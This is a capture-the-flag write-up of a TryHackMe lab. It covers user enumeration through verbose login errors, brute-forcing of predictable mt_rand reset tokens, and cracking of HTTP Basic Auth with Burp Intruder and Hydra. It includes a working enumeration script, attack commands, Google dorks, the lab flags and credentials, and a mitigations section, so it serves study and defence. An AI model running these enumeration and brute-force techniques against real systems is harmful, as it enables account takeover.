# THM - Enumeration & Brute Force

> [!NOTE]
> **Key Takeaway**
>
> Combining verbose login error enumeration, predictable 3-digit reset token brute-forcing (`mt_rand(100, 200)`), and HTTP Basic Authentication cracking (via Burp Intruder and Hydra) demonstrates how small information leaks and weak randomness/credentials chain into full administrative account compromise.

## Overview & Attack Chain

- **Platform / Context:** TryHackMe — Enumeration & Brute Force
- **Target:** `http://enum.thm` (`10.145.142.241`)
- **Primary Techniques:** Verbose error user enumeration (Python), predictable password-reset token brute-forcing (Crunch + Burp Intruder), HTTP Basic Auth brute-forcing (Burp Intruder + Hydra).

```mermaid
flowchart LR
    A["1. OpenVPN & /etc/hosts Setup"] --> B["2. Verbose Login Enumeration (script.py)"]
    B --> C["3. Valid Email: canderson@gmail.com"]
    A --> D["4. Predictable Reset Token (mt_rand 100-200)"]
    D --> E["5. Crunch + Burp Intruder (Token 170)"]
    E --> F["6. Reset admin@admin.com & Capture Flag"]
    A --> G["7. HTTP Basic Auth (/labs/basic_auth/)"]
    G --> H["8. Burp Intruder & Hydra (admin:yellow)"]
```

---

## 1. Lab Setup (OpenVPN & `/etc/hosts`)

1. Connect to the TryHackMe VPN from Kali:
   ```bash
   sudo openvpn <your-config>.ovpn
   ```
2. Map the target IP to `enum.thm` in `/etc/hosts`:
   ```bash
   echo "10.145.142.241    enum.thm" | sudo tee -a /etc/hosts
   ```

---

## 2. Verbose Error Enumeration (`http://enum.thm/labs/verbose_login/`)

The login endpoint (`/labs/verbose_login/functions.php`) returns different JSON error messages depending on whether the email exists:
- Unregistered email → `"Email does not exist."`
- Registered email + wrong password → `"Invalid password"`

### Automation (`script.py`)

```python
import requests
import sys

def check_email(email):
    url = 'http://enum.thm/labs/verbose_login/functions.php'
    headers = {
        'Host': 'enum.thm',
        'User-Agent': 'Mozilla/5.0 (X11; Linux aarch64; rv:102.0) Gecko/20100101 Firefox/102.0',
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Accept-Language': 'en-US,en;q=0.5',
        'Accept-Encoding': 'gzip, deflate',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest',
        'Origin': 'http://enum.thm',
        'Connection': 'close',
        'Referer': 'http://enum.thm/labs/verbose_login/',
    }
    data = {
        'username': email,
        'password': 'password',
        'function': 'login'
    }
    response = requests.post(url, headers=headers, data=data)
    return response.json()

def enumerate_emails(email_file):
    valid_emails = []
    invalid_error = "Email does not exist"
    with open(email_file, 'r') as file:
        emails = file.readlines()
    for email in emails:
        email = email.strip()
        if email:
            response_json = check_email(email)
            if response_json['status'] == 'error' and invalid_error in response_json['message']:
                print(f"[INVALID] {email}")
            else:
                print(f"[VALID] {email}")
                valid_emails.append(email)
    return valid_emails

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: python3 script.py <email_list_file>")
        sys.exit(1)
    email_file = sys.argv[1]
    valid_emails = enumerate_emails(email_file)
    print("\nValid emails found:")
    for valid_email in valid_emails:
        print(valid_email)
```

Running against `usernames_gmail.com.txt` identified `canderson@gmail.com`:

![Verbose login email enumeration output](../assets/thm-enum-brute-force-verbose-login.png)

- **Flag:** `THM{u$3r_3nUm3r4t10nNN}`

![Verbose login admin flag](../assets/thm-enum-brute-force-verbose-flag.png)

---

## 3. Exploiting Predictable Tokens (`http://enum.thm/labs/predictable_tokens/`)

The application generates a 3-digit numeric password-reset token with `mt_rand(100, 200)`:

```php
$token = mt_rand(100, 200);
$query = $conn->prepare("UPDATE users SET reset_token = ? WHERE email = ?");
$query->bind_param("ss", $token, $email);
$query->execute();
```

1. Trigger a password reset for `admin@admin.com`.
2. Generate the `100`–`200` wordlist with `crunch`:
   ```bash
   crunch 3 3 -o otp.txt -t %%% -s 100 -e 200
   ```
3. Capture `GET /labs/predictable_tokens/reset_password.php?token=123` in Burp Proxy and send to **Intruder**.
4. Set `§123§` as the payload position, load `otp.txt`, ensure a trailing blank line in the HTTP request, and start the Sniper attack.
5. Sorting by **Length** surfaced **token `170`** (`Length: 1127`), resetting `admin@admin.com` to password **`kxRG51Xa`**:

![Burp Intruder predictable token 170 result](../assets/thm-enum-brute-force-predictable-token-intruder.jpg)

6. Log in as `admin@admin.com` with `kxRG51Xa`:
   - **Flag:** `THM{50_pr3d1ct4BL333!!}`

![Predictable tokens admin flag](../assets/thm-enum-brute-force-predictable-token-flag.png)

---

## 4. HTTP Basic Authentication (`http://enum.thm/labs/basic_auth/`)

HTTP Basic Auth (RFC 7617) sends `Authorization: Basic <base64(username:password)>`.

### Method 1: Burp Suite Intruder
1. Capture a login attempt to `/labs/basic_auth/` and send it to **Intruder**.
2. Decode the Base64 token in `Authorization: Basic` and mark it as the payload position (`§...§`), keeping a trailing blank line after the headers (preventing `408 Request Timeout`).
3. Load `500-worst-passwords.txt` and configure **Payload processing**:
   - `Add Prefix`: `admin:`
   - `Base64-encode`
4. Remove `=` from **Payload encoding** (`URL-encode these characters`).
5. Request #88 (`YWRtaW46eWVsbG93` → `admin:yellow`) returned **`200 OK`**:

![Burp Intruder Basic Auth 200 OK](../assets/thm-enum-brute-force-basic-auth-intruder.jpg)

### Method 2: Hydra
```bash
hydra -l admin -P /home/kali/Downloads/enumeradionbruteforce/500-worst-passwords.txt enum.thm http-get /labs/basic_auth/
```

![Hydra Basic Auth brute-force output](../assets/thm-enum-brute-force-hydra-basic-auth.png)

Logging in with `admin` / `yellow`:
- **Flag:** `THM{b4$$1C_AuTTHHH}`

![Basic Auth dashboard flag](../assets/thm-enum-brute-force-basic-auth-flag.png)

---

## 5. Wayback URLs & Google Dorks

- **Wayback URLs:** Use `waybackurls <domain>` to dump archived URLs from `archive.org/web/` and uncover forgotten endpoints or backup files.
- **Google Dorks:**
  - `site:example.com inurl:admin`
  - `filetype:log "password" site:example.com`
  - `intitle:"index of" "backup" site:example.com`

---

## 6. Mitigations & Lessons Learned

- **Generic error responses:** Never distinguish between *"email not found"* and *"wrong password"* on login or reset forms.
- **Cryptographically secure tokens:** Use `random_bytes()` / `bin2hex()` instead of `mt_rand()`, enforce short TTLs, and rate-limit token verification.
- **Protect Basic Auth:** Always require HTTPS/TLS, enforce strong passwords, and apply rate limiting / lockout.
- **Hydra endpoint hygiene:** Confirm the exact protected path and HTTP module (`http-get` vs `http-post-form`) with a single test before running a full wordlist.
